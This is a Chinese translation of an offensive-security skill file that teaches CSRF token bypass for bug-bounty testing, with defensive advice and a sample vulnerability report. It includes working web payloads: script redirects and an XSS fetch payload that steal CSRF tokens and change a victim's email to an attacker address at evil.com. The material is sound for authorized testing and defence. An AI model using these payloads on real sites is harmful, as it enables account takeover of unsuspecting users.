---
name: csrf-token-bypass-techniques
title: CSRF 令牌绕过技术
description: 通过绕过薄弱或有缺陷的反 CSRF 令牌实现、SameSite Cookie 属性以及 Origin/Referer 请求头，识别并利用跨站请求伪造（CSRF）漏洞。当测试会改变状态的 Web 应用端点以检验会话骑乘攻击时使用本技能。涵盖令牌移除、令牌固定、multipart 操纵，以及与 XSS 串联实现完整绕过。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [csrf, session-riding, web-vulnerabilities, bug-bounty, token-bypass, samesite]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/csrf-token-bypass-techniques/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# CSRF 令牌绕过技术

## 使用场景
- 在测试执行状态改变操作（修改密码、更新邮箱、转账）的 Web 应用时
- 在评估反 CSRF 令牌与防御措施的稳健性时
- 在漏洞赏金挖掘中串联漏洞时（例如点击劫持到 CSRF、Self-XSS 经 CSRF 升级为存储型 XSS）
- 在审查处理基于 Cookie 的会话却缺少适当请求头的 API 实现时


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 及常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：识别与基线测试

```
# 1. 识别会改变状态的请求
# 查找会修改数据的 POST/PUT/DELETE 请求（例如更新个人资料）
# 确认会话依赖 Cookie（若严格使用请求头中的 Authorization: Bearer 令牌，则通常不易受纯 CSRF 影响）

# 2. 测试是否存在反 CSRF 防护
# 使用 Burp Suite 生成 CSRF PoC（右键请求 -> Engagement tools -> Generate CSRF PoC）
# 保存为 HTML，在以受害者身份认证的另一浏览器中打开。
# 若立即生效，则说明没有 CSRF 防护。

# 3. 分析令牌
# 应用使用的是隐藏字段、自定义请求头（X-CSRF-Token），还是双重提交 Cookie？
```

### 阶段 2：令牌校验绕过

```
# 如果令牌存在并阻止了请求，请使用 Burp Repeater 测试以下常见实现缺陷：

# 绕过 1：完全移除令牌
# 从请求中删除 CSRF 令牌参数/请求头。
# 缺陷：后端往往仅在令牌存在时才进行校验。

# 绕过 2：更改请求方法
# 将 POST 改为 GET（右键 -> Change request method）。
# 缺陷：框架可能仅对 POST 请求实施 CSRF 防护，但端点可能接受 GET 参数。

# 绕过 3：修改令牌长度/格式
# 从令牌中删除一个字符，或提交空值（csrf=""）。
# 提交一个长度相同的无效令牌，以确认校验确实在执行。

# 绕过 4：令牌与用户会话的绑定
# 以攻击者身份登录，获取攻击者的有效 CSRF 令牌。
# 以受害者身份登录，在受害者的请求中使用攻击者的令牌。
# 缺陷：令牌池是全局的，未与特定用户的会话 Cookie 绑定。

# 绕过 5：双重提交 Cookie 缺陷
# 如果应用使用双重提交（Cookie 中的令牌 == 请求体中的令牌）
# 你能否在目标域上设置 Cookie（通过子域接管、HTTP 头注入或 XSS）？
# 如果可以，将你自己已知的令牌注入受害者的 Cookie，并在 CSRF 表单中使用同一令牌。
```

### 阶段 3：Referer 与 Origin 请求头绕过

```
# 如果不使用令牌，应用可能依赖 Referer 或 Origin 请求头。

# 绕过 1：完全移除 Referer 请求头
# 许多应用会检查 Referer，但在该请求头缺失时允许请求（出于隐私原因）。
<meta name="referrer" content="no-referrer">

# 绕过 2：Referer 模式匹配缺陷
# 如果应用期望：Referer: https://target.com
# 尝试注册：target.com.attacker.com
# 尝试创建目录：attacker.com/target.com
# 尝试添加参数：attacker.com/?url=target.com

# 绕过 3：Origin 请求头绕过
# 将 Origin 改为 null。
<iframe src="data:text/html,...csrf_form_here..."></iframe> # Causes Origin: null
```

### 阶段 4：绕过 SameSite Cookie 属性

```
# SameSite 决定跨站请求中何时发送 Cookie。
# Strict：从不发送。Lax（现代默认）：在顶层导航（GET）时发送。None：始终发送（必须为 Secure）。

# 绕过 1：SameSite=Lax（GET 请求）
# 如果你发现了基于 GET 的 CSRF（阶段 2，绕过 2），若为顶层导航，Lax 不会阻止它。
<script>document.location="https://target.com/update_email?email=hacker@evil.com";</script>

# 绕过 2：SameSite=Lax（方法覆盖）
# 如果框架接受方法覆盖，可使用 GET 请求绕过 Lax，但告知框架这是 POST。
<script>document.location="https://target.com/api/update?email=evil@evil.com&_method=POST";</script>

# 绕过 3：Cookie 刷新 / 过期
# 有时 SameSite=Lax 的 Cookie 在登录后立即获得 2 分钟的“宽限期”（过去 Chrome 的特定行为，高度依赖上下文）。
```

### 阶段 5：与 XSS 串联（终极绕过）

```javascript
# 如果你在域或受信任子域的任何位置发现 XSS，CSRF 令牌将毫无防护作用。
# 你可以使用 XMLHTTPRequest/Fetch 动态读取令牌并发出请求。

// 用于绕过 CSRF 并更改邮箱的 XSS Payload 示例：
fetch('/profile') // 1. 获取包含令牌的页面
.then(response => response.text())
.then(text => {
    // 2. 使用正则表达式提取令牌
    let token = text.match(/name="csrf_token" value="(.*?)"/)[1];
    
    // 3. 发出伪造的请求
    fetch('/update_email', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/x-www-form-urlencoded',
        },
        body: `email=hacker@evil.com&csrf_token=${token}`
    });
});
```


## 🔵 蓝队检测与防御
- **强制执行**：严格校验 CSRF 令牌。对令牌缺失、为空或未通过密码学校验的请求一律拒绝。
- **会话绑定**：将 CSRF 令牌以密码学方式绑定到用户的安全会话标识符。
- **纵深防御**：对所有会话 Cookie 使用 `SameSite=Strict` 或 `Lax`。
- **自定义请求头**：对于 API，要求自定义请求头（例如 `X-Requested-With`），并依赖 CORS 策略而非令牌。
- **重新认证**：对于高度敏感的操作（修改密码、资金转账），要求用户重新输入密码。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| CSRF | 强制已认证用户在 Web 应用上执行非预期操作 |
| 反 CSRF 令牌 | 由服务器生成的、唯一的、不可预测的、会话专属的字符串，用于校验会改变状态的请求 |
| SameSite 属性 | 一种 Cookie 属性，指示浏览器是否在跨站请求中发送 Cookie |
| 双重提交（Double Submit） | 一种防御模式，将随机值同时放在 Cookie 与请求参数中发送 |
| 点击劫持（Clickjacking） | 诱骗用户点击隐藏 iframe 上的按钮（通常在 CSRF 失效时作为替代方案） |

## 输出格式
```
漏洞报告
=====================
标题：经由令牌省略的邮箱更新端点跨站请求伪造（CSRF）
严重程度：高
端点：POST /api/user/settings/email

描述：
该应用在个人资料更新表单上实施了反 CSRF 令牌。然而，后端校验逻辑仅在 POST 请求体中存在 `_csrf` 参数时才检查令牌。通过完全移除该参数，服务器便成功处理了请求。

复现步骤：
1. 登录受害者账号。
2. 打开包含自动提交表单的恶意 HTML 文件，该表单在缺少 `_csrf` 字段的情况下指向 `/api/user/settings/email`。
3. 观察到受害者的邮箱在用户无交互、不知情的情况下被成功改为攻击者的邮箱。

影响：
攻击者可通过更改受害者的邮箱地址并发起密码重置，实现完整的账户接管。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[Cross-Site Request Forgery (CSRF) Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- PortSwigger：[Bypassing CSRF Token validation](https://portswigger.net/web-security/csrf/bypassing-token-validation)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/csrf-token-bypass-techniques/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
